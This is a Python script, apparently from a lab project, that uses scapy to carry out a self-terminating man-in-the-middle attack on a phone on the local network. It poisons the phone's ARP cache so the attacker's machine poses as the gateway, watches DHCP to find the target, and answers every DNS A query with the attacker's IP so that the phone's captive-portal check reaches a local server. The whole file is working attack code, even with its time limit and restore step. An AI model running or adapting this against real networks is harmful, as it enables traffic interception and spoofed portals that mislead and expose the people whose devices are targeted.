"""Self-terminating ARP/DNS intercept for the phone's captive assessment.

Why this shape:
  * The host is non-elevated, so it cannot add 192.168.8.1 as an IP alias.
    ARP poisoning alone would deliver the phone's DNS query to our NIC, but
    Windows would drop it (IP dst is not local) before any socket sees it.
  * Therefore DNS is answered at L2: sniff the query, craft a response with
    IP src 192.168.8.1 / UDP src 53 and send it to the phone's MAC. The phone
    accepts it as the router's answer, resolves captive.apple.com to us, and
    its HTTP request then arrives at our real IP where portal_rig serves it.
  * Poison vectors: classic ARP reply *and* an ARP request whose sender
    mapping is the gateway. The request both primes the phone's cache and
    elicits a reply we can observe (proof the poison was accepted).
  * Hard 160 s lifetime, unicast only (never touches the host's own cache),
    and restores the phone's gateway mapping with the real router MAC at exit.

Usage:
    python arp_mitm_probe.py --duration 150
Evidence:
    lab/logs/mitm-<stamp>.jsonl
"""
from __future__ import annotations

import argparse
import json
import pathlib
import threading
import time

from scapy.all import (ARP, DNS, DNSRR, DHCP, Ether, IP, TCP, UDP, conf,
                       get_if_hwaddr, sendp, sniff)

ROOT = pathlib.Path(__file__).resolve().parents[2]
PHONE_IP = "192.168.8.102"
PHONE_MAC = "<WIFI_ADDRESS>"
GW_IP = "192.168.8.1"
GW_MAC = "d8:d8:66:4f:55:00"
OUR_IP = "192.168.8.166"
OUR_MAC = get_if_hwaddr("Ethernet")

LOCK = threading.Lock()
TARGETS: dict[str, dict] = {}   # mac -> {"ip": str, "last": float}
STOP = threading.Event()
LOG_PATH: pathlib.Path | None = None


def log(obj: dict) -> None:
    obj = {"t": round(time.time(), 3), **obj}
    line = json.dumps(obj, ensure_ascii=False)
    with LOCK:
        print(line, flush=True)
        if LOG_PATH is not None:
            with LOG_PATH.open("a", encoding="utf-8") as fh:
                fh.write(line + "\n")


def poison(mac: str, ip: str) -> None:
    # ARP reply: gateway is at our MAC.
    reply = (Ether(dst=mac, src=OUR_MAC) /
             ARP(op=2, psrc=GW_IP, pdst=ip, hwsrc=OUR_MAC, hwdst=mac))
    # ARP request: sender mapping gateway -> our MAC; phone must cache it.
    req = (Ether(dst=mac, src=OUR_MAC) /
           ARP(op=1, psrc=GW_IP, pdst=ip, hwsrc=OUR_MAC, hwdst="00:00:00:00:00:00"))
    sendp(reply, verbose=False)
    sendp(req, verbose=False)


def restore(mac: str, ip: str) -> None:
    pkt = (Ether(dst=mac, src=GW_MAC) /
           ARP(op=2, psrc=GW_IP, pdst=ip, hwsrc=GW_MAC, hwdst=mac))
    for _ in range(5):
        sendp(pkt, verbose=False)
        time.sleep(0.1)


def sender_loop() -> None:
    while not STOP.is_set():
        with LOCK:
            items = list(TARGETS.items())
        for mac, meta in items:
            try:
                poison(mac, meta["ip"])
            except Exception:
                pass
        STOP.wait(0.5)


def dhcp_opts(pkt) -> dict:
    out = {}
    try:
        for opt in pkt[DHCP].options:
            if isinstance(opt, tuple) and len(opt) == 2:
                k, v = opt
                out[k] = v.decode("latin-1", "replace") if isinstance(v, bytes) else v
    except Exception:
        pass
    return out


def dns_answer(pkt) -> None:
    dns = pkt[DNS]
    if dns.qr != 0 or dns.qd is None:
        return
    qname = dns.qd.qname.decode("latin-1", "replace")
    qtype = int(dns.qd.qtype)
    src_ip = pkt[IP].src
    log({"ev": "dns_query", "src": src_ip, "q": qname, "qtype": qtype,
         "sport": int(pkt[UDP].sport)})
    if qtype == 1:
        resp = (IP(src=GW_IP, dst=src_ip) /
                UDP(sport=53, dport=int(pkt[UDP].sport)) /
                DNS(id=dns.id, qr=1, aa=1, rd=1, ra=1, qd=dns.qd,
                    an=DNSRR(rrname=dns.qd.qname, type="A", ttl=30, rdata=OUR_IP)))
    else:
        resp = (IP(src=GW_IP, dst=src_ip) /
                UDP(sport=53, dport=int(pkt[UDP].sport)) /
                DNS(id=dns.id, qr=1, aa=1, rd=1, ra=1, qd=dns.qd))
    sendp(Ether(dst=pkt[Ether].src, src=OUR_MAC) / resp, verbose=False)
    log({"ev": "dns_answer", "q": qname, "qtype": qtype, "to": src_ip})


def handle(pkt) -> None:
    if Ether not in pkt:
        return
    mac = pkt[Ether].src

    if ARP in pkt:
        a = pkt[ARP]
        if a.op == 1 and a.pdst == GW_IP and a.psrc == PHONE_IP:
            with LOCK:
                TARGETS[mac] = {"ip": a.psrc, "last": time.time()}
            log({"ev": "arp_who_gw", "mac": mac, "ip": a.psrc})
            poison(mac, a.psrc)
            return
        if a.op == 2 and a.psrc == PHONE_IP and pkt[Ether].dst == OUR_MAC:
            log({"ev": "arp_reply_from_phone", "mac": mac, "ip": a.psrc})
            return

    if IP not in pkt:
        return
    ip = pkt[IP]

    if DHCP in pkt:
        # DHCP requests have ip.src 0.0.0.0 and are broadcast.
        if ip.src == "0.0.0.0" or ip.dst == "255.255.255.255":
            opts = dhcp_opts(pkt)
            if opts:
                hint = str(opts.get("hostname", ""))
                req = str(opts.get("requested_addr", ""))
                log({"ev": "dhcp", "mac": mac, "opts": opts})
                if (req == PHONE_IP or hint.lower().startswith("iphone")
                        or mac == PHONE_MAC):
                    with LOCK:
                        TARGETS[mac] = {"ip": req or PHONE_IP, "last": time.time()}
                    log({"ev": "dhcp_target", "mac": mac, "ip": req or PHONE_IP})
        return

    if ip.src == PHONE_IP or ip.dst == PHONE_IP:
        with LOCK:
            if mac in TARGETS:
                TARGETS[mac]["ip"] = ip.src if ip.src == PHONE_IP else TARGETS[mac]["ip"]
                TARGETS[mac]["last"] = time.time()
        if UDP in pkt and int(pkt[UDP].dport) == 53:
            dns_answer(pkt)
        elif TCP in pkt and 80 in (int(pkt[TCP].sport), int(pkt[TCP].dport)):
            log({"ev": "http", "src": ip.src, "dst": ip.dst,
                 "sport": int(pkt[TCP].sport), "dport": int(pkt[TCP].dport),
                 "flags": str(pkt[TCP].flags)})


def main() -> int:
    global LOG_PATH
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=150)
    ap.add_argument("--stamp", default=time.strftime("%Y%m%d-%H%M%S"))
    args = ap.parse_args()
    (ROOT / "lab" / "logs").mkdir(parents=True, exist_ok=True)
    LOG_PATH = ROOT / "lab" / "logs" / f"mitm-{args.stamp}.jsonl"
    log({"ev": "start", "our_mac": OUR_MAC, "duration": args.duration})

    with LOCK:
        TARGETS[PHONE_MAC] = {"ip": PHONE_IP, "last": time.time()}

    threading.Thread(target=sender_loop, daemon=True).start()
    try:
        sniff(filter="arp or udp or tcp", prn=handle, store=False,
              timeout=args.duration)
    except KeyboardInterrupt:
        pass
    STOP.set()
    time.sleep(1.0)
    with LOCK:
        items = list(TARGETS.items())
    for mac, meta in items:
        restore(mac, meta["ip"])
        log({"ev": "restored", "mac": mac, "ip": meta["ip"]})
    log({"ev": "done"})
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
